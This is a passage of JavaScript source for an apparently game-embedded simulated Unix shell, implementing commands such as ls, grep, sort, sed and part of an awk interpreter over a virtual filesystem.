      const node = fs.stat(c.abs(t), !!(f.d || long));
      const node2 = node && node.t === 'l' && !f.d && !long ? fs.stat(c.abs(t)) : node;
      if (!node2) { fileErr(c, 'ls', t); bad = true; continue; }
      if (node2.t === 'd' && !f.d) dirs.push({ t, node: node2 });
      else if (node2.t === 'l' && long && !f.d && fs.stat(c.abs(t)) && fs.stat(c.abs(t)).t === 'd' && t.endsWith('/')) dirs.push({ t, node: fs.stat(c.abs(t)) });
      else files.push(Object.assign(Object.create(node2), { name: t, node: node2 }));
    }
    const sortFn = (list) => {
      let l = list.slice();
      if (f.S) l.sort((a, b) => fs.size(b) - fs.size(a));
      else if (f.t) l.sort((a, b) => mtimeNum(b.mtime) - mtimeNum(a.mtime));
      if (f.r) l.reverse();
      return l;
    };
    const nowH = c.env.state.time.hour;
    const fmtLong = (items, withTotal) => {
      const rows = items.map((n) => {
        const node = n.node || n;
        const size = node.dev === 'b' || node.dev === 'c' ? '8, ' + (hash(n.name) % 16) : human ? humanSize(fs.size(node)) : String(fs.size(node));
        let name = n.name;
        const ln = node.t === 'l' ? ' -> ' + node.target : '';
        const kids = node.t === 'd' ? 2 : 1;
        return { cols: [modeStr(node) + (f.F && node.t === 'd' ? '' : ''), String(kids), f.g ? null : (f.n ? uid(node.owner) : node.owner || 'root'), f.o ? null : (f.n ? uid(node.group) : node.group || node.owner || 'root'), size, f['full-time'] ? lsDate(node.mtime, nowH, true) : lsDate(node.mtime, nowH)].filter((x) => x != null), name, ln, cls: lsClass(node), node };
      });
      const w = [];
      rows.forEach((r) => r.cols.forEach((v, i) => { w[i] = Math.max(w[i] || 0, v.length); }));
      if (withTotal) c.out('total ' + (human ? humanSize(items.reduce((a, n) => a + blocks(fs.size(n.node || n)), 0) * 1024) : items.reduce((a, n) => a + blocks(fs.size(n.node || n)), 0)));
      for (const r of rows) {
        const head = r.cols.map((v, i) => (i === 0 ? pad(v, w[i]) : i === 2 || i === 3 ? pad(v, w[i]) : lpad(v, w[i]))).join(' ') + ' ';
        const suffix = f.F || f.p ? (r.node.t === 'd' ? '/' : r.cls === 'exe' && f.F ? '*' : '') : '';
        if (colorOn) c.seg([[head, null], [r.name, r.cls], [suffix + r.ln, null]]);
        else c.out(head + r.name + suffix + r.ln);
      }
    };
    const fmtShort = (items) => {
      const its = items.map((n) => { const node = n.node || n; const suffix = f.F || f.p ? (node.t === 'd' ? '/' : lsClass(node) === 'exe' && f.F ? '*' : node.t === 'l' && f.F ? '@' : '') : ''; return { name: n.name + suffix, cls: colorOn ? lsClass(node) : null }; });
      if (one) { for (const it of its) { if (colorOn && it.cls) c.seg([[it.name, it.cls]]); else c.out(it.name); } return; }
      for (const segs of columns(its, W)) { if (colorOn) c.seg(segs); else c.out(segs.map((s) => s[0]).join('')); }
    };
    if (files.length) { const s = sortFn(files); if (long) fmtLong(s, false); else fmtShort(s); }
    const multi = targets.length > 1 || f.R;
    const listDir = (d, first) => {
      let kids = fs.list(d.node) || [];
      if (!all && !almost) kids = kids.filter((k) => !k.name.startsWith('.'));
      if (f.I) { const re = fs.globRe(f.I); kids = kids.filter((k) => !re.test(k.name)); }
      let items = kids.map((k) => ({ name: k.name, node: k, mtime: k.mtime }));
      if (all) items = [{ name: '.', node: d.node, mtime: d.node.mtime }, { name: '..', node: fs.stat(fs.dirname(d.node.path)) || d.node, mtime: d.node.mtime }].concat(items);
      items = sortFn(items);
      if (multi) { if (!first || files.length) c.out(''); c.out(d.t + ':'); }
      if (long) fmtLong(items, true); else fmtShort(items);
      if (f.R) for (const k of kids) if (k.t === 'd' && !k.noRecurse) listDir({ t: (d.t === '/' ? '' : d.t.replace(/\/$/, '')) + '/' + k.name, node: k }, false);
    };
    dirs.forEach((d, i) => listDir(d, i === 0));
    if (bad) c.code = 2;
  };
  const blocks = (size) => (size ? Math.ceil(size / 4096) * 4 : 0);
  const uid = (u) => ({ root: '0', syslog: '103', ops: '1000', 'libvirt-qemu': '64055', qemu: '107', utmp: '43', adm: '4', 'systemd-journal': '999', crontab: '107', kvm: '994', landscape: '109', shadow: '42', libvirt: '995' })[u || 'root'] || '0';
  const mtimeNum = (m) => (Array.isArray(m) ? -((2030 - m[0]) * 9000 + (12 - m[1]) * 744 + (31 - m[2]) * 24) : m == null ? -1e9 : m);
  CMD.dir = (c) => CMD.ls(Object.assign(c, { tty: false }));

  CMD.cat = (c) => {
    const { f, pos } = getopt(c.args, '');
    const ins = inputs(c, pos, 'cat');
    let k = 0;
    for (const i of ins) for (const l of i.lines) c.out(f.n || f.b ? lpad(++k, 6) + '\t' + l : l);
  };
  CMD.tac = (c) => { for (const i of inputs(c, c.args, 'tac')) for (const l of i.lines.slice().reverse()) c.out(l); };
  CMD.less = CMD.more = CMD.view = CMD.most = (c) => {
    const { pos } = getopt(c.args, '');
    if (!pos.length && !c.stdin) return c.err('Missing filename ("less --help" for help)');
    for (const i of inputs(c, pos, c.argv[0])) for (const l of i.lines) c.out(l);
  };
  CMD.nl = (c) => { let k = 0; for (const i of inputs(c, getopt(c.args, 'bsw').pos, 'nl')) for (const l of i.lines) c.out(l.trim() ? lpad(++k, 6) + '\t' + l : ''); };
  CMD.rev = (c) => { for (const i of inputs(c, c.args, 'rev')) for (const l of i.lines) c.out(l.split('').reverse().join('')); };
  function headTail(c, tail) {
    const args = c.args.map((a) => (/^-\d+$/.test(a) ? '-n' + a.slice(1) : a));
    const { f, pos } = getopt(args, 'nc');
    let n = f.n != null ? String(f.n) : '10';
    const fromStart = tail && n.startsWith('+');
    const neg = !tail && n.startsWith('-');
    n = Math.abs(parseInt(n, 10)) || (fromStart ? 1 : 10);
    const ins = inputs(c, pos, tail ? 'tail' : 'head');
    ins.forEach((i, k) => {
      if (ins.length > 1) { if (k) c.out(''); c.out('==> ' + i.name + ' <=='); }
      let ls = i.lines;
      if (ls.length && ls[ls.length - 1] === '' && i.node) ls = ls.slice(0, -1);
      const pick = tail ? (fromStart ? ls.slice(n - 1) : ls.slice(-n)) : neg ? ls.slice(0, Math.max(0, ls.length - n)) : ls.slice(0, n);
      for (const l of pick) c.out(l);
    });
    if (tail && (f.f || f.F)) c.note('(tail -f: o terminal do jogo não acompanha o arquivo ao vivo — rode de novo para ver as linhas novas)');
  }
  CMD.head = (c) => headTail(c, false);
  CMD.tail = (c) => headTail(c, true);
  CMD.wc = (c) => {
    const { f, pos } = getopt(c.args, '');
    const want = f.l || f.w || f.c || f.m ? ['l', 'w', 'c', 'm'].filter((k) => f[k]) : ['l', 'w', 'c'];
    const ins = inputs(c, pos, 'wc');
    const tot = { l: 0, w: 0, c: 0, m: 0 };
    const rows = ins.map((i) => {
      const lines = i.lines.length && i.lines[i.lines.length - 1] === '' && i.node ? i.lines.slice(0, -1) : i.lines;
      const r = { l: lines.length, w: lines.reduce((a, l) => a + l.split(/\s+/).filter(Boolean).length, 0), c: lines.reduce((a, l) => a + l.length + 1, 0) };
      r.m = r.c;
      for (const k in tot) tot[k] += r[k];
      return { r, name: i.name === '(standard input)' ? '' : i.name };
    });
    if (ins.length > 1) rows.push({ r: tot, name: 'total' });
    const single = want.length === 1 && !pos.length;
    const wdt = single ? 0 : Math.max(1, ...rows.map((x) => String(x.r.c).length), pos.length ? 0 : 7);
    for (const x of rows) c.out((want.map((k) => (single ? String(x.r[k]) : lpad(x.r[k], wdt))).join(' ') + (x.name ? ' ' + x.name : '')));
  };

  // grep
  function breToJs(p, ere, fixed, word) {
    let re;
    if (fixed) re = p.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
    else if (ere) re = p;
    else {
      re = '';
      for (let i = 0; i < p.length; i++) {
        const ch = p[i];
        if (ch === '\\' && i + 1 < p.length) { const nx = p[i + 1]; if ('|(){}?+'.includes(nx)) re += nx; else re += '\\' + nx; i++; continue; }
        if ('|(){}?+'.includes(ch)) { re += '\\' + ch; continue; }
        re += ch;
      }
    }
    re = re.replace(/\[\[:(alpha|digit|alnum|space|upper|lower|punct|xdigit):\]\]/g, (m, k) => '[' + { alpha: 'A-Za-z', digit: '0-9', alnum: 'A-Za-z0-9', space: '\\s', upper: 'A-Z', lower: 'a-z', punct: '!-\\/:-@\\[-`{-~', xdigit: '0-9A-Fa-f' }[k] + ']')
      .replace(/\[:(alpha|digit|alnum|space|upper|lower):\]/g, (m, k) => ({ alpha: 'A-Za-z', digit: '0-9', alnum: 'A-Za-z0-9', space: '\\s', upper: 'A-Z', lower: 'a-z' }[k]));
    return word ? '\\b(?:' + re + ')\\b' : re;
  }
  CMD.grep = (c) => {
    const args = c.args.map((a) => (/^-[ABC]\d+$/.test(a) ? a[0] + a[1] + ' ' + a.slice(2) : a)).flatMap((a) => (/^-[ABC] \d+$/.test(a) ? a.split(' ') : [a]));
    const { f, pos } = getopt(args, 'eABCmf', ['color', 'colour', 'include', 'exclude', 'exclude-dir', 'regexp', 'max-count']);
    const cmd = c.argv[0];
    const ere = f.E || cmd === 'egrep' || f['extended-regexp'];
    const fixed = f.F || cmd === 'fgrep';
    let pats = [];
    if (f.e) pats.push(f.e);
    if (f.regexp) pats.push(f.regexp);
    const files = pos.slice();
    if (!pats.length) { if (!files.length) { c.err('Usage: grep [OPTION]... PATTERNS [FILE]...'); c.err("Try 'grep --help' for more information."); c.code = 2; return; } pats.push(files.shift()); }
    let re;
    try { re = new RegExp(pats.map((p) => breToJs(p, ere, fixed, f.w)).join('|'), f.i || f['ignore-case'] ? 'i' : ''); } catch (e) { c.err('grep: Unmatched ( or \\('); c.code = 2; return; }
    const reG = new RegExp(re.source, re.flags + 'g');
    const recursive = f.r || f.R || f.recursive;
    const color = c.tty && (f.color || f.colour || c.sh.aliases.grep) && !f.c && !f.l && !f.L && !f.q;
    const max = f.m ? +f.m : Infinity;
    let targets = [];
    if (recursive) {
      const roots = files.length ? files : ['.'];
      const inc = f.include ? c.fs.globRe(f.include) : null;
      for (const r of roots) {
        const node = c.fs.stat(c.abs(r));
        if (!node) { c.err('grep: ' + r + ': No such file or directory'); continue; }
        if (node.t !== 'd') { targets.push({ name: r, node }); continue; }
        c.fs.each(node, (n) => {
          if (n.t !== 'f' || n === node) return;
          if (inc && !inc.test(n.name)) return;
          const rel = n.path.slice(node.path.length).replace(/^\//, '');
          targets.push({ name: (r === '.' ? '' : r.replace(/\/$/, '') + '/') + rel, node: n });
        }, { n: 3000 });
      }
    } else if (files.length) {
      for (const fl of files) {
        const node = c.fs.stat(c.abs(fl));
        if (!node) { c.err('grep: ' + fl + ': No such file or directory'); continue; }
        if (node.t === 'd') { c.err('grep: ' + fl + ': Is a directory'); continue; }
        targets.push({ name: fl, node });
      }
    } else targets = [{ name: '(standard input)', lines: c.stdin || [] }];
    const showName = !f.h && (f.H || targets.length > 1 || recursive);
    let any = false;
    const hadErr = c.code;
    for (const t of targets) {
      if (t.node && t.node.bin) { const body = c.fs.read(t.node).map(txt).join('\n'); if (re.test(body) !== !!f.v) { any = true; if (!f.q && !f.c && !f.l) c.out('grep: ' + t.name + ': binary file matches'); else if (f.l) c.out(t.name); } continue; }
      const lines = t.lines || c.fs.read(t.node).map(txt);
      let count = 0;
      const hits = [];
      lines.forEach((l, idx) => { if (count < max && re.test(l) !== !!f.v) { hits.push(idx); count++; } });
      if (hits.length) any = true;
      if (f.q) continue;
      if (f.l) { if (hits.length) c.out(t.name, null); continue; }
      if (f.L) { if (!hits.length) c.out(t.name); continue; }
      if (f.c) { c.out((showName ? t.name + ':' : '') + count); continue; }
      const A = +(f.A || f.C || 0), B = +(f.B || f.C || 0);
      const show = new Set();
      for (const h of hits) for (let k = Math.max(0, h - B); k <= Math.min(lines.length - 1, h + A); k++) show.add(k);
      let lastK = -2;
      for (const k of [...show].sort((a, b) => a - b)) {
        if ((A || B) && lastK >= 0 && k > lastK + 1) c.out('--', color ? 'dim' : null);
        lastK = k;
        const isHit = hits.includes(k);
        const sep = isHit ? ':' : '-';
        const prefix = (showName ? t.name + sep : '') + (f.n ? (k + 1) + sep : '');
        const l = lines[k];
        if (f.o && !f.v) { for (const m of l.match(reG) || []) { if (color) c.seg([[showName ? t.name : '', 'fname'], [showName ? ':' : '', 'sep'], [m, 'match']]); else c.out(prefix + m); } continue; }
        if (color && isHit && !f.v) {
          const segs = [];
          if (showName) segs.push([t.name, 'fname'], [sep, 'sep']);
          if (f.n) segs.push([String(k + 1), 'lnum'], [sep, 'sep']);
          let last = 0, m;
          reG.lastIndex = 0;
          while ((m = reG.exec(l)) && m[0]) { if (m.index > last) segs.push([l.slice(last, m.index), null]); segs.push([m[0], 'match']); last = m.index + m[0].length; }
          if (last < l.length) segs.push([l.slice(last), null]);
          c.seg(segs);
        } else c.out(prefix + l);
      }
    }
    c.code = hadErr ? 2 : any ? 0 : 1;
  };
  CMD.egrep = CMD.fgrep = CMD.grep;

  CMD.sort = (c) => {
    const { f, pos } = getopt(c.args, 'ktTo', ['key', 'field-separator']);
    let lines = [];
    for (const i of inputs(c, pos, 'sort')) lines = lines.concat(i.lines.length && i.lines[i.lines.length - 1] === '' && i.node ? i.lines.slice(0, -1) : i.lines);
    const sep = f.t || null;
    const kspec = f.k || f.key;
    const key = (l) => {
      if (!kspec) return l;
      const m = String(kspec).match(/^(\d+)(?:,(\d+))?/);
      const fields = sep ? l.split(sep) : l.trim().split(/\s+/);
      const a = +m[1] - 1, b = m[2] ? +m[2] : fields.length;
      return fields.slice(a, b).join(sep || ' ');
    };
    const num = f.n || /n/.test(String(kspec || ''));
    const hum = f.h || /h/.test(String(kspec || ''));
    const rev = f.r || /r/.test(String(kspec || ''));
    const hv = (s) => { const m = String(s).trim().match(/^([\d.]+)\s*([KMGTP]?)/i); return m ? parseFloat(m[1]) * Math.pow(1024, ' KMGTP'.indexOf((m[2] || ' ').toUpperCase())) : 0; };
    const cmp = (a, b) => {
      const ka = key(a), kb = key(b);
      if (hum) return hv(ka) - hv(kb);
      if (num) return (parseFloat(ka) || 0) - (parseFloat(kb) || 0);
      const x = f.f ? ka.toLowerCase() : ka, y = f.f ? kb.toLowerCase() : kb;
      return x.replace(/[^A-Za-z0-9 ]/g, '').toLowerCase().localeCompare(y.replace(/[^A-Za-z0-9 ]/g, '').toLowerCase()) || (x < y ? -1 : x > y ? 1 : 0);
    };
    lines = lines.map((l, i) => [l, i]).sort((a, b) => cmp(a[0], b[0]) || a[1] - b[1]).map((x) => x[0]);
    if (rev) lines.reverse();
    if (f.u) lines = lines.filter((l, i) => i === 0 || key(l) !== key(lines[i - 1]));
    for (const l of lines) c.out(l);
  };
  CMD.uniq = (c) => {
    const { f, pos } = getopt(c.args, '');
    const lines = inputs(c, pos, 'uniq')[0].lines;
    const groups = [];
    for (const l of lines) { const k = f.i ? l.toLowerCase() : l; if (groups.length && groups[groups.length - 1].k === k) groups[groups.length - 1].n++; else groups.push({ k, l, n: 1 }); }
    for (const g of groups) {
      if (f.d && g.n < 2) continue;
      if (f.u && g.n > 1) continue;
      c.out(f.c ? lpad(g.n, 7) + ' ' + g.l : g.l);
    }
  };
  function rangeList(spec) {
    return String(spec).split(',').map((p) => { const m = p.match(/^(\d*)-(\d*)$/); return m ? [m[1] ? +m[1] : 1, m[2] ? +m[2] : Infinity] : [+p, +p]; });
  }
  CMD.cut = (c) => {
    const { f, pos } = getopt(c.args, 'dfcb', ['delimiter', 'fields']);
    const d = f.d != null ? f.d : f.delimiter != null ? f.delimiter : '\t';
    const fl = f.f || f.fields;
    if (!fl && !f.c && !f.b) { c.err('cut: you must specify a list of bytes, characters, or fields'); c.err("Try 'cut --help' for more information."); return; }
    const ranges = rangeList(fl || f.c || f.b);
    const inR = (k) => ranges.some(([a, b]) => k >= a && k <= b);
    for (const i of inputs(c, pos, 'cut')) for (const l of i.lines) {
      if (fl) { if (!l.includes(d)) { if (!f.s) c.out(l); continue; } c.out(l.split(d).filter((x, k) => inR(k + 1)).join(d)); }
      else c.out(l.split('').filter((x, k) => inR(k + 1)).join(''));
    }
  };
  function trSet(s) {
    s = s.replace(/\[:upper:\]/g, 'A-Z').replace(/\[:lower:\]/g, 'a-z').replace(/\[:digit:\]/g, '0-9').replace(/\[:space:\]/g, ' \t\n').replace(/\[:alpha:\]/g, 'A-Za-z').replace(/\[:alnum:\]/g, 'A-Za-z0-9').replace(/\\n/g, '\n').replace(/\\t/g, '\t');
    let out = '';
    for (let i = 0; i < s.length; i++) { if (s[i + 1] === '-' && i + 2 < s.length) { for (let k = s.charCodeAt(i); k <= s.charCodeAt(i + 2); k++) out += String.fromCharCode(k); i += 2; } else out += s[i]; }
    return out;
  }
  CMD.tr = (c) => {
    const { f, pos } = getopt(c.args, '');
    if (!pos.length) { c.err('tr: missing operand'); return; }
    const a = trSet(pos[0]), b = pos[1] != null ? trSet(pos[1]) : '';
    const text = (c.stdin || []).join('\n');
    let out = '';
    for (const ch of text) {
      const k = a.indexOf(ch);
      if (f.d) { if (k < 0 || ch === '\n') out += ch; continue; }
      out += k >= 0 && b ? b[Math.min(k, b.length - 1)] : ch;
    }
    if (f.s) { const set = b || a; out = out.replace(new RegExp('([' + set.replace(/[\]\\^-]/g, '\\$&') + '])\\1+', 'g'), '$1'); }
    out.split('\n').forEach((l) => c.out(l));
  };
  CMD.tee = (c) => {
    const { f, pos } = getopt(c.args, '');
    for (const fl of pos) { const r = c.fs.write(c.abs(fl), c.stdin || [], f.a); if (r.err) c.err('tee: ' + fl + ': ' + (r.err === 'noent' ? 'No such file or directory' : 'Permission denied')); }
    for (const l of c.stdin || []) c.out(l);
  };
  CMD.column = (c) => {
    const { f, pos } = getopt(c.args, 'so');
    const lines = inputs(c, pos, 'column')[0].lines.filter((l) => l.trim());
    if (!f.t) { for (const l of lines) c.out(l); return; }
    const rows = lines.map((l) => (f.s ? l.split(f.s) : l.trim().split(/\s+/)));
    const w = [];
    rows.forEach((r) => r.forEach((v, i) => { w[i] = Math.max(w[i] || 0, v.length); }));
    for (const r of rows) c.out(r.map((v, i) => (i === r.length - 1 ? v : pad(v, w[i]))).join(f.o || '  '));
  };
  CMD.seq = (c) => {
    const n = c.args.map(Number);
    const [a, s, b] = n.length === 1 ? [1, 1, n[0]] : n.length === 2 ? [n[0], 1, n[1]] : n;
    for (let i = a, k = 0; (s > 0 ? i <= b : i >= b) && k < 10000; i += s, k++) c.out(String(i));
  };
  CMD.xargs = (c) => {
    const { f, pos } = getopt(c.args, 'nIL');
    const items = (c.stdin || []).join(' ').split(/\s+/).filter(Boolean);
    const cmd = pos.length ? pos : ['echo'];
    const q = (s) => "'" + s.replace(/'/g, "'\\''") + "'";
    const batches = f.I ? items.map((x) => [x]) : f.n ? Array.from({ length: Math.ceil(items.length / +f.n) }, (_, i) => items.slice(i * +f.n, i * +f.n + +f.n)) : [items];
    if (!items.length && !f.r) return;
    for (const b of batches) {
      const line = f.I ? cmd.map((a) => a.split(f.I).join(b[0])).map(q).join(' ') : cmd.map(q).concat(b.map(q)).join(' ');
      const r = c.run(line);
      for (const o of r.out) { if (typeof o === 'object' && o.c === 'err') c.err(o.t); else if (typeof o === 'object' && o.c === 'dim') c.note(o.t); else c.lines([o]); }
      if (r.code) c.code = 123;
    }
  };

  // sed
  function sedParse(script) {
    const cmds = [];
    let i = 0;
    const s = script;
    const addr = () => {
      if (s[i] === '$') { i++; return { last: true }; }
      if (/\d/.test(s[i])) { let n = ''; while (/\d/.test(s[i])) n += s[i++]; return { line: +n }; }
      if (s[i] === '/') { const j = s.indexOf('/', i + 1); const r = s.slice(i + 1, j); i = j + 1; let fl = ''; if (s[i] === 'I') { fl = 'i'; i++; } return { re: new RegExp(breToJs(r), fl) }; }
      return null;
    };
    while (i < s.length) {
      while (s[i] === ';' || s[i] === ' ' || s[i] === '\n') i++;
      if (i >= s.length) break;
      const a1 = addr();
      let a2 = null;
      if (a1 && s[i] === ',') { i++; a2 = addr(); }
      let neg = false;
      if (s[i] === '!') { neg = true; i++; }
      const op = s[i++];
      const cmd = { a1, a2, neg, op };
      if (op === 's' || op === 'y') {
        const d = s[i++];
        const parts = [];
        let cur = '';
        while (i < s.length && parts.length < 2) {
          if (s[i] === '\\' && s[i + 1] === d) { cur += d; i += 2; continue; }
          if (s[i] === d) { parts.push(cur); cur = ''; i++; continue; }
          cur += s[i++];
        }
        let fl = '';
        while (i < s.length && /[gipI0-9]/.test(s[i])) fl += s[i++];
        cmd.re = parts[0]; cmd.rep = parts[1] || ''; cmd.fl = fl;
        if (op === 's') cmd.rx = new RegExp(breToJs(parts[0]), (fl.includes('g') ? 'g' : '') + (/[iI]/.test(fl) ? 'i' : ''));
      } else if (op === 'a' || op === 'i' || op === 'c') {
        while (s[i] === ' ' || s[i] === '\\') i++;
        let j = s.indexOf(';', i); if (j < 0) j = s.length;
        cmd.text = s.slice(i, j); i = j;
      }
      cmds.push(cmd);
    }
    return cmds;
  }
  function sedRun(cmds, lines, quiet) {
    const out = [];
    const st = cmds.map(() => ({ on: false }));
    const match = (a, l, n, isLast) => (a.last ? isLast : a.line != null ? n === a.line : a.re.test(l));
    for (let n = 1; n <= lines.length; n++) {
      let l = lines[n - 1];
      const isLast = n === lines.length;
      let del = false, quit = false;
      const extra = [], before = [];
      for (let k = 0; k < cmds.length && !del; k++) {
        const cm = cmds[k];
        let sel = true;
        if (cm.a1 && !cm.a2) sel = match(cm.a1, l, n, isLast);
        else if (cm.a1 && cm.a2) {
          if (!st[k].on) { if (match(cm.a1, l, n, isLast)) { st[k].on = true; sel = true; if (cm.a2.line != null && cm.a2.line <= n) st[k].on = false; } else sel = false; }
          else { sel = true; if (match(cm.a2, l, n, isLast)) st[k].on = false; }
        }
        if (cm.neg) sel = !sel;
        if (!sel) continue;
        if (cm.op === 's') {
          const nth = parseInt(cm.fl, 10);
          let count = 0, did = false;
          const nl = l.replace(new RegExp(cm.rx.source, cm.rx.flags.includes('g') || nth ? cm.rx.flags.replace('g', '') + 'g' : cm.rx.flags), (...m) => {
            count++;
            if (nth && count !== nth) return m[0];
            did = true;
            return cm.rep.replace(/\\(\d)|&|\\n/g, (x, d) => (x === '&' ? m[0] : x === '\\n' ? '\n' : m[+d] || ''));
          });
          l = nl;
          if (did && cm.fl.includes('p')) extra.push(l);
        } else if (cm.op === 'd') del = true;
        else if (cm.op === 'p') extra.push(l);
        else if (cm.op === 'q') quit = true;
        else if (cm.op === '=') before.push(String(n));
        else if (cm.op === 'a') extra.push(cm.text);
        else if (cm.op === 'i') before.push(cm.text);
        else if (cm.op === 'c') { l = cm.text; }
        else if (cm.op === 'y') { const a = cm.re, b = cm.rep; l = l.split('').map((ch) => (a.includes(ch) ? b[a.indexOf(ch)] : ch)).join(''); }
      }
      out.push(...before);
      if (!del && !quiet) out.push(...l.split('\n'));
      out.push(...extra.filter((x, i) => !(i === 0 && cmds.some((cm) => cm.op === 'p') && false)));
      if (quit) break;
    }
    return out;
  }
  CMD.sed = (c) => {
    const { f, pos } = getopt(c.args, 'ef', ['expression', 'in-place']);
    const scripts = [];
    if (f.e) scripts.push(f.e);
    if (f.expression) scripts.push(f.expression);
    const files = pos.slice();
    if (!scripts.length) { if (!files.length) { c.err('Usage: sed [OPTION]... {script-only-if-no-other-script} [input-file]...'); return; } scripts.push(files.shift()); }
    let cmds;
    try { cmds = sedParse(scripts.join(';')); } catch (e) { c.err('sed: -e expression #1, char 1: unknown command'); return; }
    const inplace = f.i || f['in-place'];
    if (inplace) {
      for (const fl of files) {
        const n = c.fs.stat(c.abs(fl));
        if (!n) { c.err("sed: can't read " + fl + ': No such file or directory'); continue; }
        const r = c.fs.write(c.abs(fl), sedRun(cmds, c.fs.read(n).map(txt), f.n));
        if (r.err) c.err('sed: couldn\'t open temporary file ' + fl + ': ' + (r.err === 'ro' ? 'Read-only file system' : 'Permission denied'));
      }
      return;
    }
    let lines = [];
    for (const i of inputs(c, files, 'sed')) lines = lines.concat(i.lines.length && i.lines[i.lines.length - 1] === '' && i.node ? i.lines.slice(0, -1) : i.lines);
    for (const l of sedRun(cmds, lines, f.n)) c.out(l);
  };

  // awk (subconjunto: padrões, print/printf, atribuições, NR/NF/$n, BEGIN/END)
  function awkCompile(src) {
    const toks = [];
    let i = 0;
    while (i < src.length) {
      const ch = src[i];
      if (/\s/.test(ch)) { if (ch === '\n') toks.push({ t: ';' }); i++; continue; }
      if (ch === '"') { let j = i + 1, s = ''; while (j < src.length && src[j] !== '"') { if (src[j] === '\\') { const n = src[j + 1]; s += n === 'n' ? '\n' : n === 't' ? '\t' : n; j += 2; continue; } s += src[j++]; } toks.push({ t: 'str', v: s }); i = j + 1; continue; }
      if (ch === '/' && (!toks.length || ['{', ';', '(', '!', '&&', '||', '~', '!~', ','].includes(toks[toks.length - 1].t) || toks[toks.length - 1].t === 'kw')) { const j = src.indexOf('/', i + 1); toks.push({ t: 're', v: new RegExp(src.slice(i + 1, j)) }); i = j + 1; continue; }
      if (/\d/.test(ch) || (ch === '.' && /\d/.test(src[i + 1]))) { let j = i; while (/[\d.]/.test(src[j])) j++; toks.push({ t: 'num', v: parseFloat(src.slice(i, j)) }); i = j; continue; }
      if (/[A-Za-z_]/.test(ch)) { let j = i; while (/\w/.test(src[j] || '')) j++; const w = src.slice(i, j); toks.push(['print', 'printf', 'BEGIN', 'END', 'if', 'else', 'length', 'next'].includes(w) ? { t: 'kw', v: w } : { t: 'id', v: w }); i = j; continue; }
      const two = src.slice(i, i + 2);
      if (['==', '!=', '>=', '<=', '&&', '||', '+=', '-=', '++', '--', '!~', '*=', '/='].includes(two)) { toks.push({ t: two }); i += 2; continue; }
      toks.push({ t: ch }); i++;
    }
    let p = 0;
    const peek = () => toks[p] || { t: 'eof' };
    const eat = (t) => { if (peek().t !== t) throw new Error('syntax error at ' + (peek().v || peek().t)); return toks[p++]; };
    // expressões
    function primary() {
      const t = peek();
      if (t.t === 'num' || t.t === 'str') { p++; return () => t.v; }
      if (t.t === 're') { p++; return (r) => (t.v.test(r.line) ? 1 : 0); }
      if (t.t === '$') { p++; const e = primary(); return (r) => { const k = Math.floor(+e(r)); return k === 0 ? r.line : r.f[k - 1] != null ? r.f[k - 1] : ''; }; }
      if (t.t === '(') { p++; const e = expr(); eat(')'); return e; }
      if (t.t === '-') { p++; const e = primary(); return (r) => -e(r); }
      if (t.t === '!') { p++; const e = primary(); return (r) => (truthy(e(r)) ? 0 : 1); }
      if (t.t === 'kw' && t.v === 'length') { p++; if (peek().t === '(') { p++; const e = peek().t === ')' ? null : expr(); eat(')'); return (r) => String(e ? e(r) : r.line).length; } return (r) => r.line.length; }
      if (t.t === 'id') {
        p++;
        const name = t.v;
        if (peek().t === '(') { p++; const args = []; while (peek().t !== ')') { args.push(expr()); if (peek().t === ',') p++; } eat(')'); return fnCall(name, args); }
        if (peek().t === '++' || peek().t === '--') { const op = toks[p++].t; return (r) => { const v = +getVar(r, name) || 0; r.v[name] = op === '++' ? v + 1 : v - 1; return v; }; }
        return (r) => getVar(r, name);
      }
      throw new Error('syntax error at ' + (t.v || t.t));
    }
    function fnCall(name, args) {
      return (r) => {
        const a = args.map((e) => e(r));
        if (name === 'toupper') return String(a[0]).toUpperCase();
        if (name === 'tolower') return String(a[0]).toLowerCase();
        if (name === 'substr') return String(a[0]).substr(Math.max(0, a[1] - 1), a[2] == null ? undefined : a[2]);
        if (name === 'int') return Math.trunc(+a[0]);
        if (name === 'sprintf') return sprintf(String(a[0]), a.slice(1));
        if (name === 'split') return String(a[0]).split(a[2] != null ? a[2] : /\s+/).length;
        return '';
      };
    }
    function mul() { let l = primary(); for (;;) { const t = peek().t; if (t === '*' || t === '/' || t === '%') { p++; const r = primary(); const a = l; l = (x) => (t === '*' ? a(x) * r(x) : t === '/' ? a(x) / r(x) : a(x) % r(x)); } else return l; } }
    function add() { let l = mul(); for (;;) { const t = peek().t; if (t === '+' || t === '-') { p++; const r = mul(); const a = l; l = (x) => (t === '+' ? +a(x) + +r(x) : a(x) - r(x)); } else return l; } }
    function concat() { let l = add(); for (;;) { const t = peek().t; if (['num', 'str', 'id', '$', '('].includes(t) || (t === 'kw' && peek().v === 'length')) { const r = add(); const a = l; l = (x) => String(a(x)) + String(r(x)); } else return l; } }
    function cmp() {
      const l = concat();
      const t = peek().t;
      if (['==', '!=', '<', '>', '<=', '>='].includes(t)) { p++; const r = concat(); return (x) => { let a = l(x), b = r(x); if (isNum(a) && isNum(b)) { a = +a; b = +b; } return (t === '==' ? a == b : t === '!=' ? a != b : t === '<' ? a < b : t === '>' ? a > b : t === '<=' ? a <= b : a >= b) ? 1 : 0; }; } // eslint-disable-line eqeqeq
      if (t === '~' || t === '!~') { p++; const rt = peek(); let re; if (rt.t === 're') { p++; re = () => rt.v; } else { const e = concat(); re = (x) => new RegExp(e(x)); } return (x) => ((re(x).test(String(l(x)))) !== (t === '!~') ? 1 : 0); }
      return l;
    }
    function and() { let l = cmp(); while (peek().t === '&&') { p++; const r = cmp(); const a = l; l = (x) => (truthy(a(x)) && truthy(r(x)) ? 1 : 0); } return l; }
    function or() { let l = and(); while (peek().t === '||') { p++; const r = and(); const a = l; l = (x) => (truthy(a(x)) || truthy(r(x)) ? 1 : 0); } return l; }
    function expr() {
      const t = peek(), t2 = toks[p + 1] || {};
      if (t.t === 'id' && ['=', '+=', '-=', '*=', '/='].includes(t2.t)) { p += 2; const r = expr(); return (x) => { const cur = +getVar(x, t.v) || 0; const v = r(x); x.v[t.v] = t2.t === '=' ? v : t2.t === '+=' ? cur + +v : t2.t === '-=' ? cur - v : t2.t === '*=' ? cur * v : cur / v; return x.v[t.v]; }; }
      if (t.t === '$' && toks[p + 2] && toks[p + 2].t === '=' && toks[p + 1].t === 'num') { const k = toks[p + 1].v; p += 3; const r = expr(); return (x) => { x.f[k - 1] = String(r(x)); x.line = x.f.join(x.OFS); return x.f[k - 1]; }; }
      return or();
    }
    function stmt() {
